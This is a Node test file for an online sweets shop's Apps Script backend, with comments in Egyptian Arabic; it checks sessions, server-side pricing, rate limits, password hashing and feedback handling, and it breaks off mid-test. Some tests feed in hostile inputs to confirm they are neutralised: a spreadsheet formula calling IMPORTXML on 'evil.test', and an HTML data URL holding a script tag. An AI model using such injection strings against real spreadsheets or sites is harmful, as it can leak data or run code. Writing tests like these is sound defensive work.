import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import {
  loadService, seedUsers, seedOrders, seedSettings, pngDataUrl, FakeBook, FakeSheet,
} from './helpers/apps-script.mjs';

// شيت شكاوى قديم بالعناوين الخمسة القديمة بس (من غير عمود الكود).
function FakeBookForLegacyFeedback() {
  const book = new FakeBook();
  book.seed('المستخدمين', []);
  seedUsers(book, [user(OWNER, 'owner1234', { role: 'owner' })]);
  book.seed('الطلبات', []);
  book.seed('الإعدادات', []);
  book.seed('الشكاوى والاقتراحات', [
    ['التاريخ', 'النوع', 'الاسم', 'الموبايل', 'النص'],
    ['2026-12-01T10:00:00.000Z', 'شكوى', 'عميل قديم', '01000000009', 'الشكوى القديمة دي'],
  ]);
  return book;
}

const OWNER = '01027478579';
const CUSTOMER = '01000000001';
const OTHER = '01000000002';

function passwordHash(password, salt) {
  return createHash('sha256').update(`${salt}:${password}`, 'utf8').digest('hex');
}

function user(phone, password, extra = {}) {
  const salt = `salt-${phone}`;
  return { phone, hash: passwordHash(password, salt), salt, ...extra };
}

function serviceWith(overrides = {}) {
  const service = loadService(overrides);
  const users = overrides.users || [user(CUSTOMER, 'pass1234'), user(OTHER, 'other1234'), user(OWNER, 'owner1234', { role: 'owner' })];
  seedUsers(service.book, users);
  seedOrders(service.book, overrides.orders || []);
  seedSettings(service.book, overrides.settings || { delivery_fee: '20' });
  return service;
}

function login(service, phone, password) {
  return service.run('login', { phone, password });
}

function tokenFor(service, phone = CUSTOMER, password = 'pass1234') {
  const result = login(service, phone, password);
  assert.equal(result.ok, true, `login failed for ${phone}: ${result.error}`);
  return result.token;
}

function ordersRows(service) {
  const sheet = service.book.getSheetByName('الطلبات');
  const header = sheet.data[0];
  return sheet.data.slice(1).filter((row) => row && row[0]).map((row) => {
    const obj = {};
    header.forEach((name, index) => { obj[name] = row[index]; });
    return obj;
  });
}

/* ===== ١) الهوية والجلسة ===== */

test('createOrder بدون توكن بيترفض ومش بيسجل حاجة', () => {
  const service = serviceWith();
  const result = service.run('createOrder', {
    id: 'R-TEST0001',
    customer_phone: CUSTOMER,
    items: JSON.stringify([{ id: '1', qty: 2 }]),
  });
  assert.equal(result.ok, false);
  assert.equal(result.code, 'session');
  assert.equal(ordersRows(service).length, 0);
});

test('createOrder بتوكن منتهي/غير موجود بيقول إن الجلسة انتهت', () => {
  const service = serviceWith();
  const result = service.run('createOrder', {
    id: 'R-TEST0002',
    token: 'a'.repeat(64),
    items: JSON.stringify([{ id: '1', qty: 1 }]),
  });
  assert.equal(result.ok, false);
  assert.equal(result.sessionExpired, true);
});

/* ===== ٢) السعر والكمية من السيرفر ===== */

test('السعر والاسم من الكتالوج مش من العميل', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const result = service.run('createOrder', {
    id: 'R-PRICE001',
    token,
    customer_name: 'عميل',
    customer_phone: CUSTOMER,
    city: 'كفر الشيخ',
    address: 'شارع ١',
    items: JSON.stringify([{ id: '1', name: 'اسم مزيّف', price: 0.01, qty: 2 }]),
  });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.subtotal, 30);
  assert.equal(result.total, 50);
  const [row] = ordersRows(service);
  assert.equal(row['اسم الصنف'], 'إكلير');
  assert.equal(Number(row['سعر الصنف']), 15);
  assert.equal(Number(row['الكمية']), 2);
});

test('صنف غير موجود أو غير متوفر بيترفض', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const missing = service.run('createOrder', { id: 'R-MISS0001', token, items: JSON.stringify([{ id: '999', qty: 1 }]) });
  assert.equal(missing.ok, false);
  const unavailable = service.run('createOrder', { id: 'R-MISS0002', token, items: JSON.stringify([{ id: '3', qty: 1 }]) });
  assert.equal(unavailable.ok, false);
  assert.match(unavailable.error, /غير متوفر/);
  assert.equal(ordersRows(service).length, 0);
});

test('الكمية خارج الحد (صفر، ٢١، ٠٫٣) بتترفض ونص الكيلو مقبول', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const half = service.run('createOrder', { id: 'R-HALF0001', token, items: JSON.stringify([{ id: '2', qty: 0.5 }]) });
  assert.equal(half.ok, true, half.error);
  [0, 21, 0.3].forEach((qty, index) => {
    const result = service.run('createOrder', { id: `R-QTY000${index}`, token, items: JSON.stringify([{ id: '1', qty }]) });
    assert.equal(result.ok, false, `qty ${qty} should fail`);
  });
  assert.equal(ordersRows(service).length, 1);
});

test('الطلب بيرتبط برقم صاحب الحساب مش رقم التوصيل', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const result = service.run('createOrder', {
    id: 'R-ADDR0001',
    token,
    customer_phone: '01111111111',
    city: 'القاهرة',
    address: 'عنوان تاني',
    items: JSON.stringify([{ id: '1', qty: 1 }]),
  });
  assert.equal(result.ok, true, result.error);
  const [row] = ordersRows(service);
  assert.equal(row['هاتف الحساب'], CUSTOMER);
  assert.equal(row['هاتف العميل'], '01111111111');
});

test('نفس كود الطلب مرتين = طلب واحد', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const first = service.run('createOrder', { id: 'R-DUP00001', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const second = service.run('createOrder', { id: 'R-DUP00001', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(first.ok, true);
  assert.equal(second.ok, true);
  assert.equal(second.duplicate, true);
  assert.equal(ordersRows(service).length, 1);
});

test('حد أقصى للطلبات لكل حساب في الساعة', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  let accepted = 0;
  for (let i = 0; i < 8; i += 1) {
    const result = service.run('createOrder', { id: `R-RATE000${i}`, token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
    if (result.ok) accepted += 1;
    else assert.equal(result.code, 'rate');
  }
  assert.equal(accepted, 6);
});

/* ===== ٦) حقن المعادلات ===== */

test('أي نص من العميل بيبدأ بـ = أو + أو - أو @ بيتحول لنص، والاسم من الحساب', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const result = service.run('createOrder', {
    id: 'R-FORM0001',
    token,
    customer_name: '=IMPORTXML("http://evil.test","//x")',
    city: '+20',
    address: '@SUM(A1)',
    notes: '-1+1',
    items: JSON.stringify([{ id: '1', qty: 1 }]),
  });
  assert.equal(result.ok, true, result.error);
  const [row] = ordersRows(service);
  // الاسم بيتاخد من سجل الحساب، مش من اللي المتصفح بعته.
  assert.equal(row['اسم العميل'], 'عميل');
  assert.equal(row['المدينة'], "'+20");
  assert.match(String(row['العنوان']), /^'@SUM/);
});

test('اسم صاحب الحساب لو بدأ بعلامة معادلة بيتحول لنص', () => {
  const service = serviceWith({ users: [user(CUSTOMER, 'pass1234', { name: '=SUM(A1)' })] });
  const token = tokenFor(service);
  const result = service.run('createOrder', {
    id: 'R-FORM0002',
    token,
    city: 'القاهرة',
    address: 'شارع ١',
    items: JSON.stringify([{ id: '1', qty: 1 }]),
  });
  assert.equal(result.ok, true, result.error);
  const [row] = ordersRows(service);
  assert.equal(row['اسم العميل'], "'=SUM(A1)");
});

/* ===== ٤) صور التحويل ===== */

test('صورة التحويل بتتحفظ خاصة ومفيش أي مشاركة علنية', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const result = service.run('createOrder', {
    id: 'R-IMG00001',
    token,
    items: JSON.stringify([{ id: '1', qty: 1 }]),
    receipt_data: pngDataUrl(),
    receipt_name: 'transfer.png',
  });
  assert.equal(result.ok, true, result.error);
  assert.equal(service.shares.length, 0);
  assert.equal(service.createdFiles.length, 1);
  assert.equal(service.createdFiles[0].mime, 'image/png');
  assert.match(String(ordersRows(service)[0]['رابط الإيصال']), /drive\.google\.com/);
});

test('ملف مش صورة أو أكبر من ٢ ميجا بيترفض', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const html = `data:text/html;base64,${Buffer.from('<script>alert(1)</script>').toString('base64')}`;
  const fake = `data:image/png;base64,${Buffer.from('<html>not a png at all</html>').toString('base64')}`;
  const big = pngDataUrl(3 * 1024 * 1024);
  [html, fake, big].forEach((data, index) => {
    const result = service.run('createOrder', {
      id: `R-BAD0000${index}`, token, items: JSON.stringify([{ id: '1', qty: 1 }]), receipt_data: data,
    });
    assert.equal(result.ok, false, `payload ${index} should fail`);
  });
  assert.equal(service.createdFiles.length, 0);
  assert.equal(ordersRows(service).length, 0);
});

/* ===== ٧) طلباتي والإجمالي ===== */

test('myOrders بترجع الإجمالي وبتشوف الطلب حتى لو رقم التوصيل مختلف', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  service.run('createOrder', {
    id: 'R-TOTAL001',
    token,
    customer_phone: '01111111111',
    city: 'طنطا',
    address: 'شارع ٥',
    items: JSON.stringify([{ id: '1', qty: 3 }]),
  });
  const mine = service.run('myOrders', { token });
  assert.equal(mine.ok, true);
  assert.equal(mine.orders.length, 1);
  const [order] = mine.orders;
  assert.equal(order.id, 'R-TOTAL001');
  assert.equal(order.subtotal, 45);
  assert.equal(order.delivery, 20);
  assert.equal(order.total, 65);
  assert.equal(order.address.phone, '01111111111');
});

test('myOrders بتشوف صفوف قديمة ملهاش عمود هاتف الحساب', () => {
  const service = serviceWith({
    orders: [['R-OLD00001', '2026-12-01T10:00:00.000Z', 'قديم', CUSTOMER, 'كفر الشيخ', 'شارع ٢', 'cod', 'new', '1', 'إكلير', '15', '2', '', '', '', '', '']],
    users: [user(CUSTOMER, 'pass1234')],
  });
  // بنعيد بناء التبويب بعناوين قديمة من غير عمود «هاتف الحساب».
  const legacyHeaders = ['الكود', 'التاريخ', 'اسم العميل', 'هاتف العميل', 'المدينة', 'العنوان', 'الدفع', 'الحالة',
    'كود الصنف', 'اسم الصنف', 'سعر الصنف', 'الكمية', 'هاتف المندوب', 'اسم المندوب', 'خط سير المندوب', 'رقم التحويل', 'رابط الإيصال'];
  seedOrders(service.book, [['R-OLD00001', '2026-12-01T10:00:00.000Z', 'قديم', CUSTOMER, 'كفر الشيخ', 'شارع ٢', 'cod', 'new', '1', 'إكلير', '15', '2', '', '', '', '', '']], { headers: legacyHeaders });
  const token = tokenFor(service);
  const mine = service.run('myOrders', { token });
  assert.equal(mine.ok, true);
  assert.equal(mine.orders.length, 1);
  // طلب قديم ملهوش توصيل مسجل: بنعرض مجموع الأصناف (30) ونسيب التوصيل فاضي بدل رقم مخمّن.
  assert.equal(mine.orders[0].subtotal, 30);
  assert.equal(mine.orders[0].delivery, null);
  assert.equal(mine.orders[0].total, null);
});

test('طلب حد تاني مش بيظهرش، و order.get مش بيرجّعه', () => {
  const service = serviceWith();
  const mine = tokenFor(service, CUSTOMER);
  const other = tokenFor(service, OTHER, 'other1234');
  service.run('createOrder', { id: 'R-PRIV0001', token: other, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const list = service.run('myOrders', { token: mine });
  assert.equal(list.orders.length, 0);
  const single = service.run('orderGet', { token: mine, id: 'R-PRIV0001' });
  assert.equal(single.ok, false);
  assert.equal(single.code, 'notfound');
  const own = service.run('orderGet', { token: other, id: 'R-PRIV0001' });
  assert.equal(own.ok, true);
  assert.equal(own.order.total, 35);
});

/* ===== ٣) كلمة السر وقفل المحاولات ===== */

test('setPassword مش بتغيّر كلمة سر رقم مش صاحب الجلسة', () => {
  const service = serviceWith();
  const otherToken = tokenFor(service, OTHER, 'other1234');
  const forbidden = service.run('setPassword', { token: otherToken, phone: CUSTOMER, current: '', next: 'hacked123' });
  assert.equal(forbidden.ok, false);
  assert.equal(forbidden.code, 'forbidden');
  // رمز المالك لوحده مبقاش كفاية
  service.properties.set('OWNER_PIN_HASH', 'a'.repeat(64));
  const pinOnly = service.run('setPassword', { phone: CUSTOMER, pinHash: 'a'.repeat(64), current: '', next: 'hacked123' });
  assert.equal(pinOnly.ok, false);
  // من غير توكن ساري مرفوض حتى لو كلمة السر الحالية صح
  const noToken = service.run('setPassword', { phone: CUSTOMER, current: 'pass1234', next: 'newpass123' });
  assert.equal(noToken.ok, false);
  assert.equal(noToken.code, 'session');
  // صاحب الحساب بتوكن ساري + كلمة السر الحالية يقدر
  const ownToken = tokenFor(service, CUSTOMER, 'pass1234');
  const own = service.run('setPassword', { token: ownToken, phone: CUSTOMER, current: 'pass1234', next: 'newpass123' });
  assert.equal(own.ok, true, own.error);
  assert.equal(login(service, CUSTOMER, 'newpass123').ok, true);
});

test('قفل المحاولات بمهلة مش نهائي', () => {
  const service = serviceWith();
  for (let i = 0; i < 5; i += 1) login(service, CUSTOMER, 'wrong');
  const locked = login(service, CUSTOMER, 'pass1234');
  assert.equal(locked.ok, false);
  assert.match(locked.error, /محاولات كثيرة/);
  service.clock.now += 16 * 60 * 1000;
  const after = login(service, CUSTOMER, 'pass1234');
  assert.equal(after.ok, true, after.error);
});

/* ===== ٣) رمز المالك ===== */

test('تسجيل رمز المالك أول مرة محتاج كود الإعداد', () => {
  const service = serviceWith();
  const noCode = service.run('registerOwnerPin', { pin: '1234' });
  assert.equal(noCode.ok, false);
  service.run('setOwnerCode', 'SETUP-9911');
  const wrong = service.run('registerOwnerPin', { pin: '1234', setup_code: 'nope' });
  assert.equal(wrong.ok, false);
  const ok = service.run('registerOwnerPin', { pin: '1234', setup_code: 'SETUP-9911' });
  assert.equal(ok.ok, true, ok.error);
  assert.ok(service.properties.get('OWNER_PIN_SALT'));
  assert.ok(service.properties.get('OWNER_PIN_V2'));
  assert.equal(service.properties.get('OWNER_PIN_HASH'), undefined);
});

test('رمز المالك الصحيح بيرجّع توكن، والغلط بيقفل بمهلة', () => {
  const service = serviceWith();
  service.run('setOwnerCode', 'SETUP-9911');
  service.run('registerOwnerPin', { pin: '1234', setup_code: 'SETUP-9911' });
  const good = service.run('checkOwnerPinHash', { pin: '1234' });
  assert.equal(good.ok, true, good.error);
  assert.ok(good.token);
  const gate = service.run('ownerGate', { token: good.token });
  assert.equal(gate.ok, true);
  for (let i = 0; i < 5; i += 1) service.run('checkOwnerPinHash', { pin: '0000' });
  const locked = service.run('checkOwnerPinHash', { pin: '1234' });
  assert.equal(locked.ok, false);
  assert.equal(locked.locked, true);
  service.clock.now += 11 * 60 * 1000;
  const after = service.run('checkOwnerPinHash', { pin: '1234' });
  assert.equal(after.ok, true, after.error);
});

test('الهاش المحمول القديم لسه بيشتغل للتوافق بس بيدي علم', () => {
  const service = serviceWith();
  const legacy = 'b'.repeat(64);
  service.properties.set('OWNER_PIN_HASH', legacy);
  const result = service.run('checkOwnerPinHash', { pinHash: legacy });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.legacy, true);
  assert.equal(result.upgrade, true);
});

/* ===== التوكنات ===== */

test('التوكن بيتخزن في تبويب الجلسات كبصمة SHA-256 بتاريخ انتهاء', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const sessions = service.book.getSheetByName('الجلسات');
  assert.ok(sessions, 'sessions sheet missing');
  const hash = createHash('sha256').update(token, 'utf8').digest('hex');
  // التوكن نفسه ما ينفعش يبقى مكتوب في الشيت: اللي بيتخزن بصمته بس.
  assert.equal(sessions.data.some((line) => line[0] === token), false, 'التوكن نص صريح في الشيت');
  const row = sessions.data.find((line) => line[0] === hash);
  assert.ok(row, 'صف البصمة مش موجود');
  assert.equal(row[1], CUSTOMER);
  assert.ok(Number(row[3]) > service.clock.now);
  service.clock.now += 31 * 24 * 60 * 60 * 1000;
  service.cache.clear();
  const expired = service.run('myOrders', { token });
  assert.equal(expired.ok, false);
  assert.equal(expired.sessionExpired, true);
});

/* ===== العروض السارية على السيرفر ===== */

test('عرض نسبة ساري بيطبّق على السعر اللي بيتسجل', () => {
  const service = serviceWith({
    catalog: {
      ok: true,
      data: {
        items: [{ code: '1', name: 'إكلير', price: '100', unit: 'قطعة', available: '1' }],
        categories: [],
        offers: [{ code: 'o1', name: 'خصم', type: 'نسبة', value: '10', scope: 'كل المتجر', target: 'الكل', start: '2026-12-01', end: '2026-12-31', status: 'مفعّل' }],
        ads: [],
        settings: { delivery_fee: '20' },
      },
    },
  });
  const token = tokenFor(service);
  const result = service.run('createOrder', { id: 'R-OFFER001', token, items: JSON.stringify([{ id: '1', qty: 2 }]) });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.subtotal, 180);
  assert.equal(ordersRows(service)[0]['سعر الصنف'], 90);
});

test('عرض منتهي أو مش مفعّل مش بيتطبق', () => {
  const service = serviceWith({
    catalog: {
      ok: true,
      data: {
        items: [{ code: '1', name: 'إكلير', price: '100', unit: 'قطعة', available: '1' }],
        categories: [],
        offers: [
          { code: 'o1', name: 'قديم', type: 'نسبة', value: '10', scope: 'كل المتجر', target: 'الكل', start: '2026-11-01', end: '2026-11-30', status: 'مفعّل' },
          { code: 'o2', name: 'موقوف', type: 'نسبة', value: '50', scope: 'كل المتجر', target: 'الكل', status: 'موقوف' },
        ],
        ads: [],
        settings: { delivery_fee: '20' },
      },
    },
  });
  const token = tokenFor(service);
  const result = service.run('createOrder', { id: 'R-OFFER002', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.subtotal, 100);
});

/* ===== ٦) منع التكرار بمفتاح العميل وحد الطلبات ===== */

test('طلبين بنفس الأصناف والكميات وطريقة الدفع بيتسجلوا طلبين مش واحد', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const payload = {
    token, customer_name: 'عميل', customer_phone: CUSTOMER, city: 'كفر الشيخ', address: 'شارع ١',
    items: JSON.stringify([{ id: '1', qty: 2 }]), payment: 'cod',
  };
  const first = service.run('createOrder', { ...payload, id: 'R-SAME0001' });
  const second = service.run('createOrder', { ...payload, id: 'R-SAME0002' });
  assert.equal(first.ok, true, first.error);
  assert.equal(second.ok, true, second.error);
  assert.equal(second.duplicate, undefined, 'التاني مش تكرار');
  assert.notEqual(first.id, second.id);
  assert.equal(ordersRows(service).length, 2, 'الطلبين اتسجلوا');
});

test('إعادة إرسال نفس المحاولة بمفتاح التكرار بترجع نفس الطلب ومش بتتسجل تاني', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const payload = {
    token, customer_name: 'عميل', customer_phone: CUSTOMER, city: 'كفر الشيخ', address: 'شارع ١',
    items: JSON.stringify([{ id: '1', qty: 2 }]), payment: 'cod', idempotency_key: 'idem-key-0001',
  };
  const first = service.run('createOrder', { ...payload, id: 'R-IDEM0001' });
  const retry = service.run('createOrder', { ...payload, id: 'R-IDEM0002' });
  assert.equal(first.ok, true, first.error);
  assert.equal(retry.ok, true, retry.error);
  assert.equal(retry.duplicate, true);
  assert.equal(retry.id, first.id, 'نفس رقم الطلب');
  assert.equal(ordersRows(service).length, 1, 'طلب واحد بس في الشيت');
});

test('إعادة الإرسال مش بتاكل من حد الطلبات', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const base = { token, items: JSON.stringify([{ id: '1', qty: 1 }]), payment: 'cod' };
  // ٤ طلبات جديدة، كل واحد اتبعت مرتين (٨ محاولات). الحد ٦ في الساعة.
  for (let i = 1; i <= 4; i += 1) {
    const key = `idem-retry-${i}`;
    const first = service.run('createOrder', { ...base, id: `R-RATE000${i}`, idempotency_key: key });
    const again = service.run('createOrder', { ...base, id: `R-RATE001${i}`, idempotency_key: key });
    assert.equal(first.ok, true, `order ${i}: ${first.error}`);
    assert.equal(again.duplicate, true, `retry ${i} should be duplicate`);
  }
  assert.equal(ordersRows(service).length, 4, '٤ طلبات');
  // طلب خامس جديد لسه مقبول: المحاولات المكررة ما استهلكتش الحد.
  const fifth = service.run('createOrder', { ...base, id: 'R-RATE0005', idempotency_key: 'idem-retry-5' });
  assert.equal(fifth.ok, true, fifth.error);
});

test('حد الطلبات بيوقف الطلب الجديد الزيادة', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const base = { token, items: JSON.stringify([{ id: '1', qty: 1 }]), payment: 'cod' };
  for (let i = 1; i <= 6; i += 1) {
    const result = service.run('createOrder', { ...base, id: `R-LIM000${i}`, idempotency_key: `idem-lim-${i}` });
    assert.equal(result.ok, true, `order ${i}: ${result.error}`);
  }
  const extra = service.run('createOrder', { ...base, id: 'R-LIM0007', idempotency_key: 'idem-lim-7' });
  assert.equal(extra.ok, false);
  assert.equal(extra.code, 'rate');
  assert.equal(ordersRows(service).length, 6);
});

/* ===== ٧) كود ثابت للشكوى والحذف بيه ===== */

test('الشكوى ليها كود ثابت بيرجع في القائمة والحذف بيمشي عليه', () => {
  const service = serviceWith();
  const created = service.run('createFeedback', { text: 'الطلب وصل متأخر شوية', type: 'شكوى', phone: '01000000001' });
  assert.equal(created.ok, true, created.error);
  assert.match(created.id, /^F[0-9A-F]{10}$/);
  const ownerToken = tokenFor(service, OWNER, 'owner1234');
  const list = service.run('listFeedback', { token: ownerToken });
  assert.equal(list.ok, true, list.error);
  assert.equal(list.count, 1);
  assert.equal(list.feedback[0].id, created.id, 'نفس الكود في القائمة');
  const removed = service.run('deleteFeedback', { token: ownerToken, id: created.id });
  assert.equal(removed.ok, true, removed.error);
  assert.equal(removed.deleted, 1);
  const after = service.run('listFeedback', { token: ownerToken });
  assert.equal(after.count, 0);
});

test('حذف الشكوى بالتاريخ والنص لسه شغال للتطبيقات القديمة', () => {
  const service = serviceWith();
  const created = service.run('createFeedback', { text: 'اقتراح نضيف فرع تاني', type: 'اقتراح', phone: '01000000002' });
  assert.equal(created.ok, true, created.error);
  const ownerToken = tokenFor(service, OWNER, 'owner1234');
  const list = service.run('listFeedback', { token: ownerToken });
  const row = list.feedback[0];
  const removed = service.run('deleteFeedback', { token: ownerToken, date: row.date, text: row.text });
  assert.equal(removed.ok, true, removed.error);
  assert.equal(service.run('listFeedback', { token: ownerToken }).count, 0);
});

test('شكاوى قديمة من غير عمود الكود بياخدوا كود محسوب ثابت', () => {
  const book = new FakeBookForLegacyFeedback();
  const service = loadService({ book });
  const ownerToken = tokenFor(service, OWNER, 'owner1234');
  const first = service.run('listFeedback', { token: ownerToken });
  const second = service.run('listFeedback', { token: ownerToken });
  assert.equal(first.count, 1);
  assert.match(first.feedback[0].id, /^F[0-9A-F]{10}$/);
  assert.equal(first.feedback[0].id, second.feedback[0].id, 'الكود ثابت بين القراءتين');
  const removed = service.run('deleteFeedback', { token: ownerToken, id: first.feedback[0].id });
  assert.equal(removed.ok, true, removed.error);
});

/* ===== ٨) تشفير كلمات السر PBKDF2 ===== */

test('التسجيل بيخزن كلمة السر بـPBKDF2 والدخول شغال', () => {
  const service = loadService();
  seedUsers(service.book, []);
  seedOrders(service.book, []);
  seedSettings(service.book, { delivery_fee: '20' });
  const created = service.run('signup', { phone: '01000000033', name: 'عميل جديد', password: 'strong-pass-1' });
  assert.equal(created.ok, true, created.error);
  const sheet = service.book.getSheetByName('المستخدمين');
  const header = sheet.data[0];
  const hashAt = header.indexOf('password_hash');
  const stored = String(sheet.data[1][hashAt]);
  // الشكل الجديد معياري: pbkdf2s$<rounds>$<hex> — والاختبار اللي تحت بيتأكد إنه مطابق لمكتبة معيارية.
  assert.match(stored, /^pbkdf2s\$\d+\$[0-9a-f]{64}$/, 'الشكل الجديد المعياري');
  const ok = service.run('login', { phone: '01000000033', password: 'strong-pass-1' });
  assert.equal(ok.ok, true, ok.error);
  const bad = service.run('login', { phone: '01000000033', password: 'strong-pass-2' });
  assert.equal(bad.ok, false);
});

test('كلمة سر قديمة (SHA-256) بتشتغل وبتترقّى لـPBKDF2 من غير ما الحساب يتقفل', () => {
  const service = serviceWith();
  const before = service.book.getSheetByName('المستخدمين');
  const header = before.data[0];
  const hashAt = header.indexOf('password_hash');
  assert.equal(service.run('login', { phone: CUSTOMER, password: 'pass1234' }).ok, true);
  const stored = String(before.data[1][hashAt]);
  assert.match(stored, /^pbkdf2s\$\d+\$/, 'اترقّت للشكل المعياري بعد أول دخول');
  // نفس كلمة السر لسه شغالة بعد الترقية.
  assert.equal(service.run('login', { phone: CUSTOMER, password: 'pass1234' }).ok, true);
});

test('التسجيل بيرجّع توكن جلسة شغال على طول', () => {
  const service = loadService();
  seedUsers(service.book, []);
  seedOrders(service.book, []);
  seedSettings(service.book, { delivery_fee: '20' });
  const created = service.run('signup', { phone: '01000000044', name: 'عميل تاني', password: 'strong-pass-2' });
  assert.equal(created.ok, true, created.error);
  assert.ok(created.token, 'فيه توكن مع التسجيل');
  const orders = service.run('createOrder', {
    id: 'R-NEWUSER01', token: created.token, items: JSON.stringify([{ id: '1', qty: 1 }]), payment: 'cod',
  });
  assert.equal(orders.ok, true, orders.error);
});

/* ===== ٩) بصمة البناء ===== */

test('version.info بيرجّع بصمة البناء', () => {
  const service = serviceWith();
  const info = service.run('versionInfo', {});
  assert.equal(info.ok, true);
  assert.equal(typeof info.build, 'string');
  assert.ok(info.build.length > 0);
});

test('المحاكي بيرفض HMAC بمصفوفة أرقام زي المنصة الحقيقية', () => {
  const service = serviceWith();
  assert.throws(
    () => service.context.Utilities.computeHmacSha256Signature([1, 2, 3], 'key'),
    /don't match the method signature/,
  );
});

test('الشكاوى: ٣ رسائل في الساعة للرقم الواحد وبعدها بتترفض', () => {
  const service = serviceWith();
  for (let i = 0; i < 3; i += 1) {
    const ok = service.run('createFeedback', { type: 'شكوى', name: 'وائل', phone: CUSTOMER, text: `رسالة رقم ${i + 1}` });
    assert.equal(ok.ok, true, ok.error);
  }
  const fourth = service.run('createFeedback', { type: 'شكوى', name: 'وائل', phone: CUSTOMER, text: 'رسالة رابعة' });
  assert.equal(fourth.ok, false);
  assert.match(fourth.error, /٣ رسائل/);
  // رقم تاني مايتأثرش بحد الرقم الأول.
  const other = service.run('createFeedback', { type: 'اقتراح', name: 'حد تاني', phone: OTHER, text: 'اقتراح من رقم تاني' });
  assert.equal(other.ok, true, other.error);
});

test('الشكاوى: اللي داخل بحساب اسمه ورقمه من الجلسة مش من الفورم', () => {
  const service = serviceWith({ users: [user(CUSTOMER, 'pass1234', { name: 'وائل فكري' })] });
  const token = tokenFor(service);
  const result = service.run('createFeedback', { token, type: 'اقتراح', name: 'اسم مزيّف', phone: '01111111111', text: 'اقتراح من الحساب' });
  assert.equal(result.ok, true, result.error);
  const sheet = service.book.getSheetByName('الشكاوى والاقتراحات');
  const header = sheet.data[0];
  const row = sheet.data[1];
  const record = {};
  header.forEach((name, index) => { record[name] = row[index]; });
  assert.equal(record['الاسم'], 'وائل فكري');
  assert.equal(record['الموبايل'], CUSTOMER);
});

test('مدة الجلسة على الخادم مطابقة لمدة الجلسة على العميل (٣٠ يوم)', async () => {
  const { SESSION_DAYS } = await import('../../assets/js/store.js');
  const source = await import('node:fs').then((fs) => fs.readFileSync(new URL('../../apps-script/users.gs', import.meta.url), 'utf8'));
  const match = source.match(/TOKEN_TTL_MS\s*=\s*(\d+)\s*\*\s*24\s*\*\s*60\s*\*\s*60\s*\*\s*1000/);
  assert.ok(match, 'مدة صلاحية التوكن مش واضحة في users.gs');
  assert.equal(Number(match[1]), SESSION_DAYS, 'مدة الجلسة على الخادم لازم تساوي SESSION_DAYS');
});

/* ===== ١٣) هيدر المتجر (محرر الهيدر) ===== */

test('header.get مفتوح للعميل وبيرجع إعدادات الهيدر من تبويب الإعدادات', () => {
  const service = serviceWith({
    settings: {
      delivery_fee: '20',
      header_line1: 'حلويات روز ميت الديبه',
      header_font: 'tajawal',
      header_size: '26',
    },
  });
  const result = service.run('headerGet', {});
  assert.equal(result.ok, true);
  assert.equal(result.header.header_line1, 'حلويات روز ميت الديبه');
  assert.equal(result.header.header_font, 'tajawal');
  assert.equal(result.header.header_line2, '', 'المفاتيح الغايبة بترجع فاضية');
});

test('إجراءات الهيدر متوصلة في الرابط: header.get مفتوح و header.save محتاج مالك', () => {
  const service = serviceWith();
  const open = JSON.parse(service.context.handle(null, { action: 'header.get' }).getContent());
  assert.equal(open.ok, true);
  const denied = JSON.parse(service.context.handle(null, { action: 'header.save', header_line1: 'اسم من حد غريب' }).getContent());
  assert.equal(denied.ok, false);
  assert.equal(service.run('headerGet', {}).header.header_line1, '');
});

test('header.save من غير مالك بيترفض ومش بيكتب حاجة', () => {
  const service = serviceWith();
  const result = service.run('headerSave', { header_line1: 'اسم من حد غريب' });
  assert.equal(result.ok, false);
  const read = service.run('headerGet', {});
  assert.equal(read.header.header_line1, '');
});

test('header.save بتوكن المالك بيكتب في تبويب الإعدادات ويرجع القيم', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerSave', {
    token,
    header_line1: 'حلويات روز ميت الديبه',
    header_line2: 'عام سعيد ٢٠٢٧',
    header_font: 'changa',
    header_size: '28',
    header_line1_color: '#ffd36a',
    header_line1_colors: '#ff0000,#00ff00',
    header_typing: 'off',
    header_typing_speed: '120',
    header_wave: 'off',
    header_sparkle: 'on',
    header_ornament: 'off',
  });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.header.header_line1, 'حلويات روز ميت الديبه');
  assert.equal(result.header.header_font, 'changa');
  assert.equal(result.header.header_size, '28');
  assert.equal(result.header.header_typing, 'off');
  assert.equal(result.header.header_wave, 'off');
  assert.equal(result.header.header_ornament, 'off');
  assert.equal(result.header.header_line1_colors, '#ff0000,#00ff00');
  assert.ok(result.header.header_updated, 'وقت الحفظ بيتسجل');

  // القراءة من الشيت نفسه (مش من رد الحفظ).
  assert.equal(service.run('headerGet', {}).header.header_line1, 'حلويات روز ميت الديبه');

  // الحفظ التاني بيحدّث نفس الصفوف، ما بيكرّرهاش.
  const again = service.run('headerSave', { token, header_line1: 'اسم تاني' });
  assert.equal(again.ok, true);
  const sheet = service.book.getSheetByName('الإعدادات');
  const keys = sheet.data.slice(1).map((row) => row[0]);
  assert.equal(new Set(keys).size, keys.length, 'مفيش مفاتيح مكررة');
});

test('header.save بينضف القيم البايظة قبل ما تكتب في الشيت', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerSave', {
    token,
    header_line1: '   اسم   المتجر  ',
